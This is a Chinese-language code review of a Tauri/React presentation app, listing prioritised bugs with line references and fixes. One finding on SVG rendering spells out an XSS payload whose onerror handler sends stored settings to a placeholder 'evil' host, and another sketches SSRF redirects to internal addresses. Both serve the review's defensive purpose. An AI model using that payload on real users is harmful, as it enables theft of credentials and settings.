# 代码质量与类型安全审查（Senior Engineer 视角）

- 审查对象：`ppt-agent`（Tauri 2 + React 18 + TS + Zustand，~43.5k 行 TS/TSX）
- 审查日期：2026-11-10
- 审查方式：只读取证（read / grep / git log/show）。**未修改 `src/` 任何文件，未执行任何 git 写操作。**
- 基线：`tsc --noEmit` 干净、无 ESLint、104 测试文件全绿、branches 覆盖率 66.2%

## 量化导航（仅用于定位，结论以下方逐条代码为准）

| 指标 | 数量 | 说明 |
|---|---|---|
| `as unknown as` | 68 | 全部在测试或明确的边界转换处，单独看不算问题；但 `storage.ts:293` 与 `project-backup.ts:28` 这两处把 **Zod 校验结果**强转成 `Deck`，是真实的结构断层（见 #6） |
| `as any` | 0 | 无 |
| `@ts-ignore` / `@ts-expect-error` | 0 | 无，值得肯定 |
| 非空断言 `!.` / `!` | 140 | 多为测试；生产中 `image-search.ts:146-147`、`deck-quality.ts:121` 有真实空值风险（见 #11） |
| `catch` | 118 | 其中大量为「静默 skip」；`storage.ts` 索引自愈链路的 8 处 `catch {}` 会掩盖数据损坏（见 #4） |
| `JSON.parse` | 29 | 生产代码中全部有 try 包裹，**唯独** `storage.ts:155` 的 settings 与 `deck-quality.ts:241` 的图表数据语义不同（见 #10） |
| `dangerouslySetInnerHTML` | 1 | `SvgViewer.tsx:86`，来源为 LLM 输出（见 #7） |
| `setTimeout`/`setInterval` | 29 | `adapter.ts:208` 的清理缺口是真实的泄漏点（见 #5） |
| `createObjectURL` | 4 处生产 | 已配对 revoke，无泄漏 |

---

## P0

### #1 [P0] `repairDeck` 是白名单重建，`slides[].svg` / `svgStale` 未在名单内——**每次加载 deck 都会静默丢弃整份设计真相 SVG，并在 2 秒后被自动保存覆盖写盘**

**位置**：`src/services/storage/deck-repair.ts:71-75`（重建入口）、`src/services/storage/deck-repair.ts:77-117`（白名单字段）、`src/services/storage/deck-parse.ts:29`、`src/services/storage.ts:288-293`

```ts
// deck-repair.ts:71
const repaired: ValidDeck["slides"][number] = {
  id: ensureString(slide.id) || crypto.randomUUID(),
  layout: layout as ValidDeck["slides"][number]["layout"],
  title: ensureString(slide.title) || "",
};
// 之后逐字段 if 判断回填：subtitle/body/notes/metric/quote/attribution/
// bullets/items/elements/chart/image/sourceRefs —— 共 11 个字段
// 【没有 svg，没有 svgStale】
```

而 schema 明确允许这两字段存在，所以 Zod 校验**不会报错**，数据在无人察觉的情况下蒸发：

```ts
// deck-schema.ts:95-98
// X1 链路：设计真相 SVG，必须持久化
svg: z.string().optional(),
// SVG 过期标记：结构化内容被编辑后为 true，提示重画同步
svgStale: z.boolean().optional(),
```

**触发场景（用户视角，100% 必现）**：
1. 用户用 AI 生成一份带 SVG 的 10 页 deck（每页 `slide.svg` 是完整的 1280×720 SVG 文本，单页数 KB~数十 KB）。
2. 关闭应用，重新打开项目（`Editor.tsx:212` → `load(id)` → `deck.ts:169` `loadDeck` → `storage.ts:288` `parseStoredDeck` → `deck-parse.ts:29` `repairDeck`）。
3. `repairDeck` 返回的每页只剩 `{id, layout, title, ...}`，**`svg` 字段消失**。
4. 用户看到的效果：预览区从「精美排版页」变成空白占位（`preview/index.tsx:292` `slide.svg ? <SvgViewer/> : <EmptyPreview/>`）；`staleSlides`（`Editor.tsx:156`）恒为空，重画入口消失；导出走 `index.ts:108` `needsFallback = slides.some(s => !s.svg)` → **整份 deck 退化为 render-ir 旧降级链路**，视觉保真度大幅下降。
5. **致命的一步**：`store/deck.ts:97-100` 的 `debouncedPersist` 在任意一次编辑后 2 秒触发 `persist()` → `saveDeck(deck)`，把「已丢 SVG 的 deck」写回磁盘。原文件被不可逆覆盖，用户从此无法恢复。`use-keyboard-shortcuts.ts:23` 的 30s 自动保存同样会触发。

**为什么是最严重的一条**：
- 违反 `deck-schema.ts:95` 自己写的注释「设计真相 SVG，**必须持久化**」——schema 允许、repair 丢弃、Zod 不报，三者契约断裂。
- 静默失败：无 warning、无 toast、无 console，用户只会觉得「AI 生成的东西第二天不见了」。
- 影响面 100%：只要走 `loadDeck` 就会触发，不是边角场景。
- 无测试覆盖：`deck-repair.test.ts` 109 行只覆盖 palette / metric / quote / timeline，**没有一条断言 `svg` 存活**；`storage.migration.test.ts` 的 v1 fixture 本身就不含 svg，所以测试全绿也发现不了。

**修法**：
```ts
// deck-repair.ts repairSlide 内补回（并可顺手收紧 schema 一致性）
if (typeof slide.svg === "string" && slide.svg.trim()) {
  repaired.svg = slide.svg;
  if (slide.svgStale === true) repaired.svgStale = true;
}
```
更根本的修法：把 `repairSlide` 从「白名单重建」改为「以 schema 为准的 pick/透传」——当前手写白名单每加一个 Slide 字段（`svg` 就是第 12 个被漏掉的）就要改两处，注定持续漏。同时补一条回归测试：构造含 `svg` 的 v2 deck → `parseStoredDeck` → 断言 `data.slides[0].svg === 原值`。

**置信度**：高（0.95）。逐行核对了 `repairSlide` 的全部 11 个回填分支，确认 `svg`/`svgStale` 不在其中；schema 侧确认 optional 不会拦；持久化侧确认 `debouncedPersist` 会覆盖写盘。唯一未能实机验证的是「运行应用复现」，但代码路径是单向确定的。

---

## P1

### #2 [P1] `moveSlide` 只校验 `if (!s.deck)`，`splice` 越界时把 `undefined` 插进 slides —— 历史记录与索引持久化被污染，且 Zustand state 里出现非法元素

**位置**：`src/store/deck.ts:390-407`

```ts
moveSlide: (from, to) => {
  set((s) => {
    if (!s.deck) return s;              // 只挡了 deck 为 null
    const snap = snapshot(s.deck);
    debouncedPersist(get);
    const slides = [...s.deck.slides];
    const [moved] = slides.splice(from, 1);   // from 越界 → moved === undefined
    slides.splice(to, 0, moved);              // undefined 被插入
    return { deck: { ...s.deck, slides, ... } };
  });
},
```

对比同文件其他方法都有边界保护（`updateSlideSvgLive` 有 `!s.deck.slides[index]` 检查、`undo/redo` 有 `past.length === 0` 检查），`moveSlide` 是唯一漏掉的。而 `apply.ts:158-162` 的同类逻辑（deck-patch 的 `move_slide`）**正确**地做了 `if (toIndex < 0) toIndex = 0; if (toIndex > slides.length) toIndex = slides.length;`——同一个操作在两处实现，一处有钳制一处没有。

**触发场景**：
- 直接路径：`intent-parser.ts:81-91` 解析用户自然语言。用户说「把第 5 页移到第 9 页」而 deck 只有 3 页时，`from=4, to=8` 会被 `from < slides.length && to < slides.length` 挡住——这条路径**安全**。
- 真实触发路径：`sortable-slide-item.tsx:189` `moveSlide(index, index - 1)` 与 `:202` `moveSlide(index, index + 1)` 的 `index` 来自渲染时的 props，`total` 也来自 props。若用户在拖拽/点击的同时另一处（如 AI patch job 落盘、另一标签页）删掉了一页，React 尚未重渲染，`index` 就是陈旧的：`index === total - 1` 时 `moveSlide(index, index + 1)` 让 `to = total`，`splice(total, 0, moved)` 在合法末端插入（无害）；但 `index` 已 `>= slides.length` 时 `splice(index, 1)` 返回 `[]`，`moved` 为 `undefined`，随后 `pushHistory` 已把**旧快照**推入 `past`，deck.slides 里混入 `undefined`。
- 用户看到什么：`deck.slides` 含 `undefined` 后，下一次渲染 `.map(s => s.id)` 直接 `TypeError: Cannot read properties of undefined`，整个编辑器白屏（无 ErrorBoundary 包裹大纲列表）；`persist()` 把含 `undefined` 的数组写盘（`JSON.stringify` 会把 `undefined` 变成 `null`），重新打开时 Zod 的 `slides: z.array(slideSchema)` 报错 → `loadDeck` 返回 `null` → 首页出现「项目不存在」，**项目文件事实上损坏**。

**修法**：
```ts
moveSlide: (from, to) => {
  set((s) => {
    if (!s.deck) return s;
    const n = s.deck.slides.length;
    if (!Number.isInteger(from) || !Number.isInteger(to)) return s;
    if (from < 0 || from >= n) return s;
    const target = Math.max(0, Math.min(to, n - 1));
    ...
    const [moved] = slides.splice(from, 1);
    if (!moved) return s;   // 双保险
    slides.splice(target, 0, moved);
```

**置信度**：中高（0.75）。越界本身在生产 UI 需要「并发删页 + 陈旧 index」才触发，不是日常必经路径；但缺少钳制是确凿的防御缺口，且后果（写坏 deck 文件）与 #1 同级。

---

### #3 [P1] `generateSlideSvg` 的 finally 在 `rawGenerate` 外层，`pageLevelSignal` 的超时 timer 在**异常路径**上依赖 finally——但 abort 后的 `chat()` 若忽略 signal，90s 超时形同虚设，且 timer 最长存活 5 分钟

**位置**：`src/engine/svg/executor.ts:60-81`（信号构造）、`:171-172` / `:279-281`（try/finally）

```ts
function pageLevelSignal(signal, timeLimitMs) {
  const controller = new AbortController();
  const onAbort = () => controller.abort();
  if (signal) {
    if (signal.aborted) controller.abort();
    else signal.addEventListener("abort", onAbort, { once: true });
  }
  const timeoutId = setTimeout(() => controller.abort(), timeLimitMs);  // 90s 或 300s
  return { signal: controller.signal, cleanup: () => { clearTimeout(timeoutId); signal?.removeEventListener("abort", onAbort); } };
}
```

`cleanup` 的调用点是 `executor.ts:279-281` 的 `finally`，位于 `try { ... }`（`:171`）内——即 `rawGenerate` **被调用之后**才建立。这条链路本身没问题。问题在别处：`pageLevelSignal` 的返回值在 `:121` 拿到后，`:123` 才定义 `rawGenerate`，`try` 在 `:171` 才开始。若 `:112` 的 `buildSvgGenPrompt` 或 `:116` 的 `clipBaseSvg` **同步抛错**（例如 prompt 拼接遇到超预期结构），此时 `:121` 已经创建了 timer 却永远走不到 `finally`——泄漏一个最长 300s（本地模型档 `PAGE_TIME_LIMIT_LOCAL_MS`）的 timer 和挂在用户 signal 上的 listener。

**触发场景**：整份 deck 生成中某一页在 prompt 构建期抛错 → `isolatePageFailures` 隔离该页并继续 → 每失败一页泄漏一个 timer + 一个 listener。生成 30 页、失败 10 页，就是 10 个待触发的 `setTimeout` 挂在 `opts.signal` 上；`opts.signal` 是整份 deck 级的，`{once:true}` 只在 abort 时移除，不 abort 就一直挂着。用户看到：生成结束后内存不释放，后续重试越来越慢（listener 累积导致每次 abort 遍历的 listener 越来越多）。

**修法**：把 `pageLevelSignal` 的创建移进 `try` 的第一行，或直接包一层：
```ts
const pageLevel = pageLevelSignal(opts.signal, timeLimitMs);
try {
  return await (async () => { /* 现有全部逻辑 */ })();
} finally { pageLevel.cleanup(); }
```
即让「创建 → try」之间没有任何可抛代码。

**置信度**：中（0.6）。`buildSvgGenPrompt` 当前实现是同步纯字符串拼接，实际抛错概率低；但「资源创建在 try 之外」是确定的模式缺陷，且 `executor.ts:121` 与 `:171` 之间隔了 50 行（含 `rawGenerate` 定义），重构时极易被改成真的可抛。

---

### #4 [P1] `storage.ts` 索引自愈链路的批量 `catch { /* skip */ }`：一个损坏的 deck 文件会让该 deck 从首页**永久消失**，而自愈逻辑反而把「丢失的 deck」写进索引

**位置**：`src/services/storage.ts:388-400`、`:413-425`、`:463-477`、`:495-507`（四段同构 `try { JSON.parse } catch { /* skip */ }`）、`:529-533`（merge 写回）

```ts
// :413-425（Tauri 分支，web 分支 :388 同构）
try {
  const deck = JSON.parse(raw) as Deck;
  index.push({ id: deck.id, title: deck.title, slidesCount: deck.slides.length, ... });
} catch {
  /* skip */
}
```

三个叠加的缺陷：
1. `JSON.parse(raw) as Deck` 是**无校验**强转。若文件是合法 JSON 但缺 `slides`，`deck.slides.length` 在 `try` 内抛 `TypeError` → 被 `catch` 吞掉 → 该 deck 不进索引。
2. `:524-533` 的 `listDecks` 对账自愈只做「索引里没有、磁盘上有 → 补进索引」，**不做反向「索引里有、磁盘上坏了 → 报告」**。所以 #1 的 deck 每次首页加载都会被 `scanMissingDeckMetas` 尝试、每次都被静默跳过，永远不出现。
3. `rebuildIndex`（`:366-371`）在 `readIndex` 返回 `null`（索引损坏）时被调用，它用 `scanDeckFileMetas` 的结果**直接覆盖** index.json（`:369` `await writeIndex(dir, index)`）——如果此时扫描因 #1 漏掉了几个 deck，覆盖后的索引就永久性地少了这些条目。

**触发场景**：磁盘上一个 deck 文件因断电截断成半截 JSON，或用户手工编辑了项目 JSON 导致 `slides` 变 `null`。用户打开首页 → 该项目在列表中消失 → 用户以为「数据丢了」→ 反复重启无效（因为从不会被修复，只会被跳过）→ 若此时恰好索引也损坏触发 `rebuildIndex`，则连「曾经存在」的痕迹都被覆写。

**修法**：
1. `scanDeckFileMetas` / `scanMissingDeckMetas` 改用 `parseStoredDeck(raw)`（已有 Zod 校验 + repair），失败时 `warnings.push` 并**把文件列入「损坏清单」**，至少 console.error 带文件名，不要 `/* skip */`。
2. `listDecks` 返回值增加 `corrupted: string[]`，首页展示「N 个项目文件损坏」提示，给用户导出/修复的机会。
3. `rebuildIndex` 覆盖前先备份旧 index.json（`index.json.bak`）。

**置信度**：高（0.85）。`catch { /* skip */ }` 与「只增不减」的对账逻辑是逐行确认的；触发需要文件损坏，属低频但后果是数据「看起来永久丢失」。

---

### #5 [P1] `chatStream` 浏览器分支的 `AbortSignal` listener 永不移除 + `clearTimeout` 在异常路径被跳过——长会话下 listener 累积

**位置**：`src/services/llm/adapter.ts:207-222`

```ts
const controller = new AbortController();
const timeoutId = setTimeout(() => controller.abort(), 120_000);
if (req.signal) {
  req.signal.addEventListener("abort", () => controller.abort());   // ← 无 removeEventListener
}
const res = await fetch(..., { signal: controller.signal });
clearTimeout(timeoutId);   // ← 只有 fetch 成功返回才执行
```

两个独立缺陷：
1. **listener 泄漏**：`req.signal.addEventListener("abort", ...)` 没有对应的 `removeEventListener`，也没有 `{ once: true }`。对比同文件 `http-client.ts:56,73` 的 `tauriFetch` **正确**地做了 `.finally(() => signal?.removeEventListener(...))`——同一代码库里两种写法，这里漏了。
2. **timer 泄漏**：`clearTimeout` 在 `await fetch` 之后、`if (!res.ok)` 之前。若 `fetch` 抛错（网络断开/被 abort），执行流直接进 `:268` 的 `catch`，`clearTimeout` 被跳过。随后 `catch` 里 `continue` 进入下一轮重试，又新建一个 timer。`MAX_TRANSPORT_RETRY = 4`，最坏 5 个 timer 各自在 120s 后触发 `controller.abort()`——abort 的是**已废弃的 controller**，属空操作，但 timer 本身占资源 120s。

**触发场景**：用户在网络不稳定时连续生成 —— 每次传输层失败（5 次重试）× 每次生成多页（`generateDeckSvgs` 逐页串行，每页都走一次 `chatStream` 或 `chat`）。假设 20 页、每页 5 次重试全失败，就是 100 个挂在同一个 `req.signal` 上的 listener。用户点「取消」时，`req.signal.abort()` 会同步遍历这 100 个 listener 逐个调 `controller.abort()`——取消操作本身出现可见卡顿。更隐蔽的是：`req.signal` 是 deck 级 signal，若它是长生命周期的（如整个 Editor 会话复用），listener 会跨多次生成累积不释放。

**修法**：
```ts
const onAbort = () => controller.abort();
if (req.signal) {
  if (req.signal.aborted) controller.abort();
  else req.signal.addEventListener("abort", onAbort, { once: true });
}
try {
  const res = await fetch(...);
  ...
} finally {
  clearTimeout(timeoutId);
  req.signal?.removeEventListener("abort", onAbort);
}
```

**置信度**：高（0.9）。`:210` 无 remove、`:222` 的 clearTimeout 位置、`:268` catch 直接 continue——三点都是逐行确认的。

---

### #6 [P1] `loadDeck` / `project-backup` 把 Zod 校验结果 `as unknown as Deck` 强转——`ValidDeck` 与 `Deck` 是两套独立维护的类型，schema 漏字段时编译器完全沉默（正是 #1 得以长期存在的根因）

**位置**：`src/services/storage.ts:293`、`src/services/project-backup.ts:28`

```ts
// storage.ts:293
return result.data as unknown as Deck;
// project-backup.ts:28
const deck = parsed.data as unknown as Deck;
```

`ValidDeck = z.infer<typeof deckSchema>`（`deck-schema.ts:119`）而 `Deck` 来自 `@/types/deck`。两者**没有任何编译期关联**——`deckSchema` 里少写一个字段，`z.infer` 就少一个字段，`as unknown as Deck` 把这个差异完全掩盖。这就是为什么 `deck-repair.ts` 漏掉 `svg` 时 `tsc --noEmit` 依然干净：如果写成 `const repaired: Deck = repairSlide(...)`，TypeScript 会立刻报 `svg` 不是必填（但 `repairSlide` 返回 `ValidDeck` 而非 `Deck`，所以连这个检查也没有）。

**触发场景**：这不是「某次运行会崩」的 bug，而是**系统性防御失效**——任何人在 `Slide` 上加字段、忘了同步 `slideSchema`，`tsc` 不会报、测试可能不报、`repairDeck` 会静默丢弃，最终就是 #1 的翻版。已存在的证据就是 #1 本身：`svg` 于 `a1dbdea`（2026-07-16）加入 `types/deck.ts`，而 `deck-repair.ts` 至今未同步（`git log -S "svg" -- src/services/storage/deck-repair.ts` 输出为空）。

**修法**：建立单向断言，让编译器替人守契约：
```ts
// deck-schema.ts 内（编译期双向一致性检查）
type _SchemaCoversDeck = z.infer<typeof deckSchema> extends Deck ? true : never;
const _check1: _SchemaCoversDeck = true;
type _DeckCoversSchema = Deck extends z.infer<typeof deckSchema> ? true : never;
const _check2: _DeckCoversSchema = true;
```
任一侧不满足即编译失败，之后才允许 `return result.data`（无需 `as unknown as`）。

**置信度**：高（0.9）。类型定义与强转点均为直接阅读确认；「这是 #1 的根因」是推理结论（置信度 0.85），但类型断层本身是确凿的。

---

### #7 [P1] `SvgViewer` 的 `dangerouslySetInnerHTML` 信任链在**运行时**不成立：契约校验只在生成/导出路径调用，`loadDeck` 与项目导入路径不校验

**位置**：`src/components/SvgViewer.tsx:35-41, 86`；对照 `src/engine/svg/spec-contract.ts:20`

```tsx
// SvgViewer.tsx:38-41（注释）
// 安全说明：此处使用 dangerouslySetInnerHTML。svg 来自内部 executor 管线，
// 且已通过 spec-contract / quality checker 契约校验…来源可信，不在不可信用户输入路径上，故可接受。
dangerouslySetInnerHTML={{ __html: svg }}   // :86
```

注释的安全论证在**首次生成**时成立（`executor.ts:268` 有 `validateSvgContract` 兜底），但存在两条绕过的输入路径：
1. **项目 JSON 导入**：`project-backup.ts:24` `parseStoredDeck` → `deckSchema` 里 `svg: z.string().optional()`（`deck-schema.ts:96`）**只校验是字符串，不校验内容**，随后 `importDeckJson` 直接 `saveDeck` 落盘，`Editor` 加载后原样喂给 `SvgViewer`。
2. **`loadDeck` 磁盘读取**：同上，`parseStoredDeck` 全程没有 `validateSvgContract`。

因此「外部 JSON 文件」构成一条真实的、未经契约过滤的 SVG 注入路径：用户从同事/网络拿到一个 `.json` 项目文件 → 首页「导入项目」→ 打开 → `dangerouslySetInnerHTML` 执行。`validateSvgContract` 的 forbidden 名单（`spec-contract.ts:20` `["script","foreignObject","use","a"]`）也确实**没有拦 `on*` 事件属性**（`grep "onload\|onclick\|onerror" spec-contract.ts` 无结果）——即便走了校验，`<rect onload="...">` 也能过。

实际危害被两点削弱：现代浏览器对 `innerHTML` 插入的 `<script>` 不执行；Tauri webview 的 CSP 未在此审查范围内确认。因此**不是 P0**，但注释里「不在不可信用户输入路径上」这句话是错误的，安全论证需要修正。

**触发场景**：用户导入来源不明的项目 JSON，其中某页 `svg` 为 `<svg><image href="x" onerror="fetch('http://evil/'+localStorage['ppt-agent-data/settings.json'])"/></svg>`。若 CSP 允许内联事件，凭据即可外泄。

**修法**：
1. `parseStoredDeck` 成功后对含 `svg` 的页跑一次 `validateSvgContract`，有 error 则清空该页 svg 并 warning（而非整份拒绝）。
2. `spec-contract.ts` 增加 `on\w+\s*=` 属性拦截（正则扫 `t.raw`）。
3. 修正 `SvgViewer.tsx` 注释，明确「导入路径未经校验，依赖 CSP 兜底」。

**置信度**：中（0.65）。危险 API 与其信任链缺口是确凿的；真实可利用性取决于本项目 Tauri CSP 配置（`src-tauri/tauri.conf.json` 未在本次审查范围内逐条核对），故降为 P1 而非 P0。

---

## P2

### #8 [P2] `loadSettings` 对 `saved.providers` 无任何类型守卫就下标赋值——settings.json 被改坏时整个设置加载失败并**静默返回 null**，用户所有偏好（含语言/主题）回到默认

**位置**：`src/services/storage.ts:155-170`、`:230-232`

```ts
const saved = JSON.parse(raw) as AppSettings;   // :155 无任何校验
...
for (const id of Object.keys(PROVIDER_PRESETS) as ...) {
  if (!saved.providers[id]) {                    // :163 若 providers 缺失/非对象 → TypeError
    saved.providers[id] = { ... };
  }
}
...
} catch {           // :230 捕获一切，包括上面的 TypeError
  return null;      // :231 静默
}
```

**触发场景**：settings.json 因磁盘问题变成 `{"version":1,"providers":null}`（或手工编辑删掉了 providers 字段）→ `:163` `saved.providers[id]` 抛 `TypeError: Cannot read properties of null` → `:230` 的 `catch` 吞掉 → 返回 `null` → 上层按「无配置」处理，用户 API Key 配置全部消失（虽然 SecretStore 里密钥还在，但 `providers` 结构没了）。用户看到：重启后语言变英文、主题变默认、所有 provider 显示未配置，无从得知原因。

**修法**：`if (!saved.providers || typeof saved.providers !== "object") saved.providers = {} as ...;` 放在 `:155` 之后立即执行；`catch` 分支加 `console.error("settings.json 解析失败", e)` 并保留一份 `settings.json.bak`。

**置信度**：高（0.85）。代码路径确定，属输入损坏触发的低频场景。

---

### #9 [P2] `deck-quality.ts:421-423` / `:452-457` 用正则从**已本地化文案**里反解 HEX 做去重 key——文案格式一变，brand 级对比度去重就静默失效（同一问题每页重复报）

**位置**：`src/services/quality/deck-quality.ts:421-422`、`:452-458`；文案来源 `src/engine/svg/quality/checker.ts:1549-1562`、`:1045-1061`

```ts
// deck-quality.ts:421
const m = it.message.match(/#([0-9a-fA-F]{3,6}).*?#([0-9a-fA-F]{3,6})/);
if (m) brandPairs.add(m[1].toUpperCase() + "/" + m[2].toUpperCase());
...
// :452 同样再解一次，解不出就用 message 全文当 key
const key = m ? m[1].toUpperCase() + "/" + m[2].toUpperCase() : it.message;
```

`SvgIssue` 已经带了结构化 `params: { fg, bg, ratio, min }`（`checker.ts:1554-1559`），却不用它，而是从中文/英文自然语言里 regex 抠颜色值。`de` 注释明确说界面本地化走 `code + params`（`checker.ts:10`）——这里是该约定的例外。

**触发场景**：`checker.ts:1552` 文案为 `` `配色 token 组合「${fn} ${f}」压在「${bn} ${b}」上对比度 ${ratio} < 4.5…` ``，其中的 `f`/`b` 是 `specLock.colors` 的原始值。若某个自定义配色存的不是 `#RRGGBB` 而是 `rgb(1,2,3)` 或三位 HEX 带大写混合，regex 匹配失败 → `brandPairs` 为空 → 去重失效 → 设计中一个 token 组合不达标时，**每页都报一条 hard**。10 页 deck 报 10 条同级错误，用户以为要改 10 处，实际只需在设计面板改 1 处。

**修法**：直接读结构字段，不解析文案：
```ts
const fg = String(it.params?.fg ?? "").toUpperCase();
const bg = String(it.params?.bg ?? "").toUpperCase();
if (fg && bg) brandPairs.add(`${fg}/${bg}`);
```
（`push()` 在 `:399-408` 已经把 `params` 透传进 `QualityFinding`，字段是现成的。）

**置信度**：中高（0.8）。逻辑缺陷确凿；触发需要「非标准 HEX 的配色值」，属边界条件而非日常路径，故定 P2。

---

### #10 [P2] `extractChartValues` 与 `checkChartData` 对同一份 `data-chart-data` 用两套正则、两套校验口径——质量面板与导出锁可能给出互相矛盾的结论

**位置**：`src/services/quality/deck-quality.ts:236-252`（`extractChartValues`）vs `src/engine/svg/quality/checker.ts:267, 285, 296-326`（`checkChartData`）

```ts
// deck-quality.ts:238 —— 只取 value，且要求 typeof === "number"
const re = /<g\b[^>]*\bdata-chart-data\s*=\s*(['"])([\s\S]*?)\1/gi;
...
if (typeof v === "number" && Number.isFinite(v)) values.push(v);

// checker.ts:321-326 —— 允许数值字符串，用 Number() 转换
const badValue = points.some((p) =>
  typeof p !== "object" || p === null ||
  !Number.isFinite(Number((p as { value?: unknown }).value)));
```

`checker` 认为 `{"label":"A","value":"42"}`（字符串数值）**合法**（`Number("42")=42` 有限）；`extractChartValues` 认为它**不是数值**（`typeof "42" !== "number"`）→ 该点被跳过。此外 `deck-quality.ts:241` 的 `JSON.parse` 失败分支注释写「由 checker.checkChartData 在生成端拦截，这里跳过」——但 `checkChartData` **只在 `executor.ts:200`（生成端）被调用**，`checkSvgFindings`（`deck-quality.ts:439-445`）的 7 个 check 里没有它。

**触发场景**：导入一份旧 deck，其中图表数据写成了字符串数值。生成端没有重跑（存量文件），所以 `checkChartData` 从未拦过；`checkChartFacts` 用 `extractChartValues` 拿到空数组 → 「图表数值无法在来源材料中找到」的校验**静默跳过**（空数组不产生 finding）；而导出时 `translateChart` 能否处理字符串数值未验证。用户看到的矛盾是：质量面板说「图表没问题」，导出的 PPT 里图表数据可能为空或异常。

**修法**：把 `data-chart-data` 的解析收敛到单一函数（放 `checker.ts` 或 `engine/svg/chart-data.ts`），返回结构化的 `{ok, points, error}`，`checkChartData` 与 `extractChartValues` 都消费它；并把 `checkChartData` 加入 `checkSvgFindings` 的 groups（`deck-quality.ts:438-446`），让导出锁与生成端同一口径。

**置信度**：中（0.7）。两套口径是逐行确认的；「导出端实际会出错」这一步未运行验证，属推断。

---

### #11 [P2] `image-search.ts:146-147` 用 `!` 掩盖了上一行 filter 已经证明的性质，`p.src?.medium ?? p.src!.large!` 的 ?? 右侧是多余非空断言

**位置**：`src/services/image-search.ts:143-148`

```ts
return (data.photos ?? [])
  .filter((p) => p.src?.large)          // 只保证 src.large 存在
  .map((p) => ({
    url: p.src!.large!,                 // ← src 可能为 undefined？filter 已排除，但 TS 不知道
    thumb: p.src?.medium ?? p.src!.large!,   // ← 这里 ?? 的左侧已用 ?.，右侧再 ! 属双标
```

`filter` 的类型谓词没写成 `(p): p is PexelsPhoto & {src: {large: string}} => ...`，所以后续必须靠 `!` 才能通过编译。**触发场景**：无运行期崩溃（`filter` 确实保证了），但这是「用断言补类型系统的洞」的典型——若日后有人给 `filter` 加条件（如 `p.src?.large && p.width > 0`）或改成 `.filter(Boolean)`，`!` 立刻变成真实的 `undefined.large`。属可维护性风险，非当前 bug。

**修法**：把 `filter` 写成类型谓词，`map` 内零断言。

**置信度**：高（0.9）——确凿是风格/防御问题，按任务要求定 P2。

---

### #12 [P2] `adapter.ts:97-110` 5xx 分支 `continue` 前不 drain response body，`resp.text()` 已在 `:98` 读取所以实际安全，但 `:100` 的 4xx 分支把整个 `<err>` body 拼进用户可见错误文案，可能泄漏 provider 返回的敏感回显

**位置**：`src/services/llm/adapter.ts:97-110`（非流式）与 `:169-181`（Tauri 流式退化分支）

```ts
if (!res.ok) {
  const err = await res.text().catch(() => "未知错误");
  if (res.status >= 400 && res.status < 500) {
    throw new NonRetryableError(t("llm.requestFailed", { status: res.status, detail: err }));
  }
```

`detail: err` 把 provider 返回的原始 body 全文放进 toast。某些 provider 在 4xx 时会把请求体（**含 `messages` 全文**）或请求回显放进 error body；若 body 里还带 `Authorization` 相关提示，就会被渲染到界面上、进而可能被用户截图上报。

**触发场景**：用户用自建 OpenAI 兼容网关，鉴权失败时网关返回 `{"error":"invalid key sk-abc...","request":{...完整 body...}}`。`NonRetryableError` 消息直接进 toast，长文本还可能撑爆 toast。虽非本应用自身泄漏密钥（`apiKey` 只在 header 里），但把第三方 body 无条件当 UI 文案是失当的。

**修法**：`detail` 截断（`err.slice(0, 200)`），并且优先取 `data.error.message` 结构字段；remaining 只 `console.warn`。

**置信度**：中（0.6）。行为确定（确实全文拼入），危害取决于第三方网关实现，故 P2。

---

### #13 [P2] `importer/url.ts` 的 SSRF 黑名单是**字面量匹配**，`redirect` 逐跳校验也只在 Tauri 生效——Web 模式下 `fetch` 默认跟随重定向，`localhost` 内网跳转不受控

**位置**：`src/services/importer/url.ts:114-143`；`http-client.ts:86-104`

```ts
// url.ts:116-118 注释已自认这个缺口
// 浏览器 fetch 的 redirect:"manual" 返回 opaque response 读不到 Location，
// 仅 Tauri（走 Rust proxy）启用逐跳校验；Web 模式保持默认跟随。
if (isTauriEnv()) { /* 逐跳校验 */ } else {
  resp = await httpRequest(currentUrl, { signal: ... });   // 默认 follow
}
```

Web 模式下：首跳 `assertPublicHttpUrl` 校验通过后，服务端 302 到 `http://127.0.0.1:8080/admin`，浏览器自动跟随，**不再校验**。这是已知且已在注释中声明的限制，但代码没有任何运行期提示——用户不知道自己失去了保护。

此外 `isPrivateIPv4Host` 的解析对**十进制单段**（`http://2130706433`）处理正确，但对 URL 中的 userinfo 形式（`http://127.0.0.1@evil.com`）依赖 `new URL().hostname` 已取到 `evil.com`（正确），这部分是安全的。

**触发场景**：Web 版用户导入一个恶意短链，短链 302 到内网地址 → 应用把内网页面正文读出并作为「文档」存进项目。危害是信息泄露（内网页面内容进了项目 JSON）而非代码执行。

**修法**：Web 模式在 `importUrl` 入口 `console.warn` + 界面提示「浏览器模式不支持重定向安全校验」；或改用服务端/代理抓取。

**置信度**：高（0.85）——代码与注释都明确承认此限制，属「已知设计取舍未被暴露给用户」。

---

### #14 [P2] `deck.ts` 模块级可变状态 `lastCoalesce` / `autoSaveTimer` 在 HMR 与多 deck 切换下未完全隔离

**位置**：`src/store/deck.ts:63-67`（`lastCoalesce`）、`:93-101`（`autoSaveTimer`）

```ts
const COALESCE_WINDOW_MS = 2000;
let lastCoalesce: { key: string | null; at: number } = { key: null, at: 0 };
let autoSaveTimer: ReturnType<typeof setTimeout> | null = null;
```

`load`（`:172`）与 `createDeck`（`:197`）都重置了 `lastCoalesce`，这点是对的。但 `autoSaveTimer` 从不按 deck 隔离：切换 deck 时若上一个 deck 的 debounce timer 尚未触发，`persist()`（`:536-541`）读的是 `get().deck`——**新 deck**。旧 deck 的待落盘改动不会丢（因为 store 里已经换成新 deck，旧 deck 的改动在切换前已由 `persist` 落过，除非刚好在 2s 窗口内），但会多一次对新 deck 的无谓写盘。更实际的问题是 `pagehide`（`:104-114`）里 `void saveDeck(deck).catch(() => {})` 吞掉所有错误——关闭窗口时若写盘失败，用户完全无从知晓（这是最后一次落盘机会）。

**触发场景**：用户在 2 秒内连续切换两个项目 → 旧 timer 在新 deck 上触发 → 新 deck 被写盘一次（内容正确，仅多余 I/O）。以及：磁盘满/权限变化导致关闭时落盘失败 → 静默丢失最后 2 秒编辑。

**修法**：`autoSaveTimer` 触发时比对 `deck.id`；`pagehide` 的 catch 改为 `console.error` 并对 Tauri 用同步 IPC 或 `beforeunload` 提示。

**置信度**：中（0.55）。属设计瑕疵，实际数据丢失窗口仅 2 秒且需叠加写盘失败，故 P2 下限。

---

## 附：审查中确认「不是问题」的项（避免其他视角重复开单）

- `as any` 0 处、`@ts-ignore` 0 处——类型逃逸纪律总体良好，问题集中在 `as unknown as` 的两处边界（#6）。
